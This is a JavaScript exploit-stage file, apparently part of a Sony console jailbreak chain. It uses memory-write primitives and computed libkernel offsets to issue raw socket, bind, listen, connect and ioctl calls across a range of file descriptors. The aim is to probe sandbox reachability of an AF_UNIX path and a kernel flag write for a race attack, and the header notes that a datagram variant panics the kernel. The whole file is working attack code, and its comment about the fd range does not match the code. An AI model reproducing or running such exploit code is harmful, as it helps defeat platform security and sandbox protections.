// probe90 — AF_UNIX `/user/home` reachability + Sony 0x93 flag-write probe (fd-scan).
//
// The fd base is not stable across runs (observed first socket at 5 and at 7),
// so this version scans a fixed fd window instead of predicting one fd. It
// creates one server and one client, then applies bind/listen/connect/ioctl to
// every fd in [5, 13]; the real AF_UNIX socket answers, the rest fail
// harmlessly. No race. STREAM only: SOCK_DGRAM has a NULL pru_control and
// panics on a 0x50/0x93 command.
//
// Decision: if any b<fd> returns 0 and the matching listen works, /tmp is
// writable; the c<fd> return then says whether connect works. If every bind is
// -1, the AF_UNIX race is dead for the sandbox.
const P90_SUFFIX = (typeof KEY_NONCE === 'number' ? KEY_NONCE : 0).toString(16);
const P90_PATH = '/user/home/glbrk90_' + P90_SUFFIX;
const P90_FD_MIN = 5;
const P90_FD_MAX = 10;

function poc_run() {
  const t = native_context.targets;
  const lk = Number(t.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => lk + rva;
  const CALL = {
    socket: S(0x1bb10), // 97
    bind: S(0x1d210), // 104
    listen: S(0x1b710), // 106
    connect: S(0x1cbe0), // 98
    ioctl: S(0x1b770), // 54
  };

  const sa = (path) => {
    const p = malloc(2 + path.length + 1);
    write8(p, 2 + path.length + 1); // sun_len
    write8(p + 1, 1); // AF_UNIX
    for (let i = 0; i < path.length; i++) write8(p + 2 + i, path.charCodeAt(i) & 0xff);
    write8(p + 2 + path.length, 0);
    return { p: p, len: 2 + path.length + 1 };
  };

  const addr = sa(P90_PATH);
  const flag = malloc(4);
  write32(flag, 0);

  const calls = [{ address: CALL.socket, args: [1, 1, 0], tag: 'srv' }];
  for (let fd = P90_FD_MIN; fd <= P90_FD_MAX; fd++)
    calls.push({ address: CALL.bind, args: [fd, addr.p, addr.len], tag: 'b' + fd });
  for (let fd = P90_FD_MIN; fd <= P90_FD_MAX; fd++)
    calls.push({ address: CALL.listen, args: [fd, 1], tag: 'l' + fd });

  calls.push({ address: CALL.socket, args: [1, 1, 0], tag: 'cli' });
  for (let fd = P90_FD_MIN; fd <= P90_FD_MAX; fd++)
    calls.push({ address: CALL.connect, args: [fd, addr.p, addr.len], tag: 'c' + fd });
  for (let fd = P90_FD_MIN; fd <= P90_FD_MAX; fd++)
    calls.push({ address: CALL.ioctl, args: [fd, 0x80049301, flag], tag: 'i' + fd });

  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });
  globalThis.PROBE_OUTPUTS = [];
  return calls;
}
